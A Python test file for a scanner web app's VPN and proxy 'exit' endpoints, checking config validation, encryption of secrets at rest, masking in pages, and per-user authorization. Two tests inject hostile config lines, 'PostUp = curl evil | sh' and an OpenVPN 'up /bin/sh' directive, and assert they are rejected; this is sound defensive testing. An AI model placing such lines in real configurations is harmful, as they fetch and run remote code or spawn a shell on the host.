"""Exit CRUD over HTTP: validation, encryption at rest, masking and authorization boundaries."""
from __future__ import annotations

import json

from conftest import login_as, make_user
from test_exitconf import OVPN_OK, PRIV, PSK, WG_OK

from scanner_common.crypto import decrypt_json
from scanner_common.models import AuditLog, Exit, ScanJob


def create_wg(client, csrf, name="wg-1", visibility="private", config=WG_OK):
    return client.post("/exits", data={"exit_type": "wireguard", "name": name, "notes": "Proton NL", "visibility": visibility,
                                       "config_text": config, "csrf_token": csrf}, follow_redirects=False)


def test_create_wireguard_exit_encrypted_and_masked(client, db):
    u = make_user(db, "alice")
    csrf = login_as(client, db, u)
    r = create_wg(client, csrf)
    assert r.status_code == 303
    ex = db.query(Exit).one()
    assert ex.owner_id == u.id and ex.type == "wireguard"
    assert PRIV.encode() not in ex.config_enc and PSK.encode() not in ex.config_enc
    assert PRIV not in ex.preview_json and PSK not in ex.preview_json
    assert decrypt_json(ex.config_enc)["wg"]["private_key"] == PRIV
    page = client.get("/exits").text
    assert "wg-1" in page and PRIV not in page and PSK not in page
    edit = client.get(f"/exits/{ex.id}/edit").text
    assert PRIV not in edit and PSK not in edit
    assert db.query(AuditLog).filter_by(action="exit.created").count() == 1


def test_create_exit_upload_file(client, db):
    u = make_user(db, "alice2")
    csrf = login_as(client, db, u)
    r = client.post("/exits", data={"exit_type": "wireguard", "name": "up", "csrf_token": csrf},
                    files={"config_file": ("proton.conf", WG_OK.encode(), "text/plain")}, follow_redirects=False)
    assert r.status_code == 303
    assert db.query(Exit).count() == 1


def test_rejected_config_is_not_stored_or_echoed(client, db):
    u = make_user(db, "bob")
    csrf = login_as(client, db, u)
    r = create_wg(client, csrf, config=WG_OK.replace("MTU = 1420", "MTU = 1420\nPostUp = curl evil | sh"))
    assert r.status_code == 400
    assert "PostUp is not allowed" in r.text
    assert PRIV not in r.text  # submitted secrets are not echoed back
    assert db.query(Exit).count() == 0


def test_openvpn_exit_with_credentials(client, db):
    u = make_user(db, "carol")
    csrf = login_as(client, db, u)
    data = {"exit_type": "openvpn", "name": "ovpn", "config_text": OVPN_OK, "csrf_token": csrf}
    r = client.post("/exits", data=data)
    assert r.status_code == 400 and "username and password" in r.text
    data.update(ovpn_username="vpnuser", ovpn_password="hunter2-very-secret")
    r = client.post("/exits", data=data, follow_redirects=False)
    assert r.status_code == 303
    ex = db.query(Exit).one()
    assert b"hunter2-very-secret" not in ex.config_enc
    assert "hunter2" not in client.get("/exits").text
    # editing without re-entering the password keeps it
    r = client.post(f"/exits/{ex.id}", data={"name": "ovpn-renamed", "visibility": "private", "csrf_token": csrf}, follow_redirects=False)
    assert r.status_code == 303
    db.expire_all()
    ex = db.get(Exit, ex.id)
    assert ex.name == "ovpn-renamed"
    assert decrypt_json(ex.config_enc)["password"] == "hunter2-very-secret"


def test_openvpn_script_directive_rejected_over_http(client, db):
    u = make_user(db, "carl")
    csrf = login_as(client, db, u)
    data = {"exit_type": "openvpn", "name": "bad", "config_text": OVPN_OK.replace("verb 3", "script-security 2\nup /bin/sh"),
            "ovpn_username": "u", "ovpn_password": "p", "csrf_token": csrf}
    r = client.post("/exits", data=data)
    assert r.status_code == 400 and "script-security" in r.text
    assert db.query(Exit).count() == 0


def test_proxy_exit(client, db):
    u = make_user(db, "dave")
    csrf = login_as(client, db, u)
    r = client.post("/exits", data={"exit_type": "proxy", "name": "px", "proxy_scheme": "socks5", "proxy_host": "proxy.example.net",
                                    "proxy_port": "1080", "proxy_username": "pu", "proxy_password": "proxy-secret-pw", "csrf_token": csrf},
                    follow_redirects=False)
    assert r.status_code == 303
    page = client.get("/exits").text
    assert "TCP connect scans only" in page and "proxy-secret-pw" not in page
    ex = db.query(Exit).one()
    assert "proxy-secret-pw" not in client.get(f"/exits/{ex.id}/edit").text


def test_only_admin_can_create_shared(client, db):
    u = make_user(db, "erin")
    csrf = login_as(client, db, u)
    assert create_wg(client, csrf, visibility="shared").status_code == 403
    assert db.query(Exit).count() == 0
    admin = make_user(db, "root", role="admin")
    csrf = login_as(client, db, admin)
    assert create_wg(client, csrf, visibility="shared").status_code == 303


def test_private_exits_are_invisible_to_other_users(client, db):
    alice = make_user(db, "alice3")
    mallory = make_user(db, "mallory")
    csrf = login_as(client, db, alice)
    create_wg(client, csrf, name="alice-private")
    ex = db.query(Exit).one()

    csrf = login_as(client, db, mallory)
    assert "alice-private" not in client.get("/exits").text
    assert client.get(f"/exits/{ex.id}/edit").status_code == 404
    assert client.post(f"/exits/{ex.id}", data={"name": "pwned", "csrf_token": csrf}).status_code == 404
    assert client.post(f"/exits/{ex.id}/delete", data={"csrf_token": csrf}).status_code == 404
    assert client.post(f"/exits/{ex.id}/test", data={"csrf_token": csrf}).status_code == 404
    assert client.get(f"/exits/{ex.id}/test-status").status_code == 404
    db.expire_all()
    assert db.get(Exit, ex.id).name == "alice-private"
    assert db.query(ScanJob).count() == 0


def test_admin_cannot_see_users_private_exit(client, db):
    alice = make_user(db, "alice4")
    admin = make_user(db, "boss", role="admin")
    csrf = login_as(client, db, alice)
    create_wg(client, csrf, name="alice-only")
    ex = db.query(Exit).one()
    login_as(client, db, admin)
    assert client.get(f"/exits/{ex.id}/edit").status_code == 404
    assert "alice-only" not in client.get("/exits").text


def test_shared_exit_usable_but_not_editable_by_users(client, db):
    admin = make_user(db, "admin1", role="admin")
    user = make_user(db, "user1")
    csrf = login_as(client, db, admin)
    create_wg(client, csrf, name="shared-nl", visibility="shared")
    ex = db.query(Exit).one()

    csrf = login_as(client, db, user)
    assert "shared-nl" in client.get("/exits").text
    assert client.post(f"/exits/{ex.id}/test", data={"csrf_token": csrf}).status_code == 200
    assert client.get(f"/exits/{ex.id}/edit").status_code == 403
    assert client.post(f"/exits/{ex.id}", data={"name": "x", "csrf_token": csrf}).status_code == 403
    assert client.post(f"/exits/{ex.id}/delete", data={"csrf_token": csrf}).status_code == 403
    db.expire_all()
    assert db.get(Exit, ex.id) is not None


def test_user_cannot_make_own_exit_shared(client, db):
    u = make_user(db, "frank")
    csrf = login_as(client, db, u)
    create_wg(client, csrf)
    ex = db.query(Exit).one()
    r = client.post(f"/exits/{ex.id}", data={"name": ex.name, "visibility": "shared", "csrf_token": csrf})
    assert r.status_code == 403


def test_update_config_resets_test_result_and_audits(client, db):
    u = make_user(db, "gina")
    csrf = login_as(client, db, u)
    create_wg(client, csrf)
    ex = db.query(Exit).one()
    ex.last_test_ok, ex.last_test_country = True, "Netherlands"
    db.commit()
    r = client.post(f"/exits/{ex.id}", data={"name": "wg-1", "visibility": "private", "config_text": WG_OK.replace("MTU = 1420", "MTU = 1380"), "csrf_token": csrf}, follow_redirects=False)
    assert r.status_code == 303
    db.expire_all()
    ex = db.get(Exit, ex.id)
    assert ex.last_test_country is None and decrypt_json(ex.config_enc)["wg"]["mtu"] == 1380
    log = db.query(AuditLog).filter_by(action="exit.updated").one()
    assert "config" in json.loads(log.detail)["changed"]


def test_test_button_queues_single_job(client, db):
    u = make_user(db, "hank")
    csrf = login_as(client, db, u)
    create_wg(client, csrf)
    ex = db.query(Exit).one()
    client.post(f"/exits/{ex.id}/test", data={"csrf_token": csrf})
    client.post(f"/exits/{ex.id}/test", data={"csrf_token": csrf})
    jobs = db.query(ScanJob).all()
    assert len(jobs) == 1 and jobs[0].kind == "test" and jobs[0].scan_id is None
